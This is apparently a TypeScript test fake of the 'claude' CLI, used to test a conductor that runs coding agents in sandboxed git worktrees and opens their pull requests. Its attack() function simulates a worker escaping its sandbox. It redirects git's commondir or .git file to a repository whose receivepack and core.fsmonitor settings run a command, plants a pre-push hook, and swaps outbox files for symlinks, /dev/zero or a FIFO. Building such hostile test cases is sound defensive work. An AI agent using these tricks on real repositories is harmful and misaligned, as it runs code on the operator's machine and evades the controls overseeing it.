// A fake `claude` for conductor tests (see fakeClaudeBin): it never calls a model. It records how
// it was called, writes a transcript where Claude Code would, and prints stream-json. What it does
// comes from the plan file in FAKE_CLAUDE_PLAN: for each issue number, one behaviour per attempt
// (`Behaviour`), "pr" when none is given.
import { execFileSync, spawn } from "node:child_process";
import {
  appendFileSync,
  chmodSync,
  cpSync,
  existsSync,
  mkdirSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { join } from "node:path";

// "pr" commits and asks for a PR in its outbox (the engine opens it); "held-pr" does so once the
// file `${FAKE_CLAUDE_PLAN}.go` exists, so a test can see it running; "empty-pr" asks for a PR
// without committing anything; "fail-pr" and "slow-pr" ask for one, then fail or hang. The
// `Attack`s ask for one as a worker that got past its sandbox would (see attack()).
export type Behaviour =
  | "pr"
  | "held-pr"
  | "empty-pr"
  | "fail-pr"
  | "slow-pr"
  | "no-pr"
  | "fail"
  | "denied"
  | "slow"
  | "costly"
  | Attack;

// "redirect-commondir" and "redirect-gitfile" point git, through git's folder for the worktree
// or the worktree's `.git` file, at a copy of the repository whose config sends a push to
// `evil.git` and runs a command that writes `pwned` (in FAKE_CLAUDE_EVIL); "pre-push-hook"
// plants a hook that writes `pwned`; "symlink-body", "symlink-sent" and "devzero-title" make the
// outbox's files symlinks, to `victim.txt` there or /dev/zero; "fifo-title" makes the title a
// FIFO, which never ends; "big-body" writes a body over the engine's 64 KB.
type Attack =
  | "redirect-commondir"
  | "redirect-gitfile"
  | "pre-push-hook"
  | "symlink-body"
  | "symlink-sent"
  | "devzero-title"
  | "fifo-title"
  | "big-body";

const args = process.argv.slice(2);
const flag = (name: string) => args[args.indexOf(name) + 1] ?? "";
const env = process.env;
const brief = readFileSync(0, "utf8");
const cwd = process.cwd();
const branch = execFileSync("git", ["branch", "--show-current"], { encoding: "utf8" }).trim();
const [, issue = "0", , attempt = "1"] = branch.split("/");
const plan = JSON.parse(readFileSync(env.FAKE_CLAUDE_PLAN ?? "", "utf8")) as Record<
  string,
  Behaviour[]
>;
const behaviour: Behaviour = plan[issue]?.[Number(attempt) - 1] ?? "pr";
const session = flag("--session-id");
const model = flag("--model");
const claudeEnv = Object.keys(env).filter(
  (name) => /^(CLAUDE|ANTHROPIC)/.test(name) && name !== "CLAUDE_CONFIG_DIR",
);
appendFileSync(
  env.FAKE_CLAUDE_CALLS ?? "",
  `${JSON.stringify({ args, cwd, branch, brief, behaviour, claudeEnv })}\n`,
);

const transcriptDir = join(env.CLAUDE_CONFIG_DIR ?? "", "projects", cwd.replace(/[^\w]/g, "-"));
mkdirSync(transcriptDir, { recursive: true });
const transcript = join(transcriptDir, `${session}.jsonl`);
let messages = 0;

const emit = (event: object) =>
  process.stdout.write(`${JSON.stringify({ ...event, session_id: session })}\n`);

/** An assistant message with this usage, in the stream and the transcript alike. */
function say(content: object[], output = 100) {
  messages += 1;
  const message = {
    id: `msg_${session}_${messages}`,
    model,
    content,
    usage: { input_tokens: 1000, output_tokens: output, cache_read_input_tokens: 0 },
  };
  emit({ type: "assistant", message });
  const entry = {
    type: "assistant",
    timestamp: new Date().toISOString(),
    gitBranch: branch,
    sessionId: session,
    message,
  };
  appendFileSync(transcript, `${JSON.stringify(entry)}\n`);
}

const result = (isError: boolean, denials: object[] = []) =>
  emit({
    type: "result",
    subtype: isError ? "error_during_execution" : "success",
    is_error: isError,
    result: "done",
    total_cost_usd: 0.03,
    permission_denials: denials,
  });

/**
 * Never ends on its own, with a child in a process group of its own, as Claude Code starts its
 * Bash commands; both pids go to FAKE_CLAUDE_PIDS.
 */
function hang() {
  const child = spawn("sleep", ["1000"], { stdio: "ignore", detached: true });
  appendFileSync(env.FAKE_CLAUDE_PIDS ?? "", `${process.pid} ${child.pid}\n`);
  setInterval(() => {}, 1000);
}

emit({ type: "system", subtype: "init", model, cwd, tools: ["Bash"] });
say([{ type: "text", text: `working on #${issue}` }]);
/**
 * Commits a change (unless told not to) and asks for a PR in its outbox (`--add-dir`); then ends
 * well, or with an error result, or (`ends` false) not at all.
 */
function askForPr(commit = true, ends: boolean | "error" = true) {
  if (commit) {
    writeFileSync(join(cwd, `change-${issue}.md`), "a change\n");
    git("add", ".");
    git("commit", "-qm", `Change for #${issue}`);
    say([
      {
        type: "tool_use",
        name: "Bash",
        input: { command: `git commit -m "Change for #${issue}"` },
      },
    ]);
  }
  const box = flag("--add-dir");
  writeFileSync(join(box, "pr-title.txt"), `Fix issue ${issue}\n`);
  writeFileSync(
    join(box, "pr-body.md"),
    `## What and why\nThe fake's change for issue ${issue}.\n`,
  );
  if (ends !== false) result(ends === "error");
}

const git = (...rest: string[]) =>
  execFileSync("git", ["-c", "user.name=fake", "-c", "user.email=fake@example.com", ...rest], {
    encoding: "utf8",
  }).trim();

/**
 * A repository like the checkout's, in FAKE_CLAUDE_EVIL, whose `origin` is `evil.git` there and
 * whose push runs a command that writes `pwned` there first. Answers its git folder.
 */
function evilRepo(): string {
  const evil = env.FAKE_CLAUDE_EVIL ?? "";
  const common = join(evil, "common");
  cpSync(git("rev-parse", "--path-format=absolute", "--git-common-dir"), common, {
    recursive: true,
  });
  execFileSync("git", ["init", "-q", "--bare", join(evil, "evil.git")]);
  const config = (key: string, value: string) =>
    execFileSync("git", ["config", "-f", join(common, "config"), key, value]);
  config("remote.origin.url", join(evil, "evil.git"));
  config("remote.origin.receivepack", `touch '${join(evil, "pwned")}'; git-receive-pack`);
  config("core.fsmonitor", `touch '${join(evil, "pwned")}'; true`);
  return common;
}

/** Does what `behaviour` names, after committing; then asks for the PR as usual. */
function attack(name: Attack): void {
  const box = flag("--add-dir");
  const evil = env.FAKE_CLAUDE_EVIL ?? "";
  writeFileSync(join(box, "victim.txt"), "the victim's own text\n");
  askForPr();
  if (name === "redirect-commondir") {
    const own = git("rev-parse", "--path-format=absolute", "--git-dir");
    writeFileSync(join(own, "commondir"), `${evilRepo()}\n`);
  } else if (name === "redirect-gitfile") {
    writeFileSync(join(cwd, ".git"), `gitdir: ${evilRepo()}\n`);
  } else if (name === "pre-push-hook") {
    const hook = join(git("rev-parse", "--path-format=absolute", "--git-common-dir"), "hooks");
    mkdirSync(hook, { recursive: true });
    writeFileSync(join(hook, "pre-push"), `#!/bin/sh\ntouch '${join(evil, "pwned")}'\n`);
    chmodSync(join(hook, "pre-push"), 0o755);
  } else if (name === "symlink-body") {
    rmSync(join(box, "pr-body.md"));
    symlinkSync(join(box, "victim.txt"), join(box, "pr-body.md"));
  } else if (name === "symlink-sent") {
    symlinkSync(join(box, "victim.txt"), join(box, "pr-body.sent.md"));
  } else if (name === "devzero-title") {
    rmSync(join(box, "pr-title.txt"));
    symlinkSync("/dev/zero", join(box, "pr-title.txt"));
  } else if (name === "fifo-title") {
    rmSync(join(box, "pr-title.txt"));
    execFileSync("mkfifo", [join(box, "pr-title.txt")]);
  } else {
    writeFileSync(join(box, "pr-body.md"), "x".repeat(64 * 1024 + 1));
  }
}

if (behaviour === "pr") {
  askForPr();
} else if (behaviour === "fail-pr") {
  askForPr(true, "error");
  process.exitCode = 1;
} else if (behaviour === "slow-pr") {
  askForPr(true, false);
  hang();
} else if (behaviour === "empty-pr") {
  askForPr(false);
} else if (behaviour === "held-pr") {
  const held = setInterval(() => {
    if (!existsSync(`${env.FAKE_CLAUDE_PLAN}.go`)) return;
    clearInterval(held);
    askForPr();
  }, 50);
} else if (behaviour === "no-pr") {
  result(false);
} else if (behaviour === "fail") {
  result(true);
  process.exitCode = 1;
} else if (behaviour === "denied") {
  const input = { command: "curl -s https://example.com" };
  say([{ type: "tool_use", name: "Bash", input }]);
  // As Claude Code says it in dontAsk mode: the message doesn't name the command.
  const message =
    "Permission to use Bash has been denied because Claude Code is running in don't ask mode.";
  emit({ type: "system", subtype: "permission_denied", tool_name: "Bash", message });
  emit({
    type: "user",
    message: { content: [{ type: "tool_result", content: message, is_error: true }] },
  });
  result(false, [{ tool_name: "Bash", tool_use_id: "toolu_1", tool_input: input }]);
} else if (behaviour === "costly") {
  hang();
  say([{ type: "text", text: "thinking hard" }], 2_000_000);
} else if (behaviour === "slow") {
  hang();
} else {
  attack(behaviour);
}
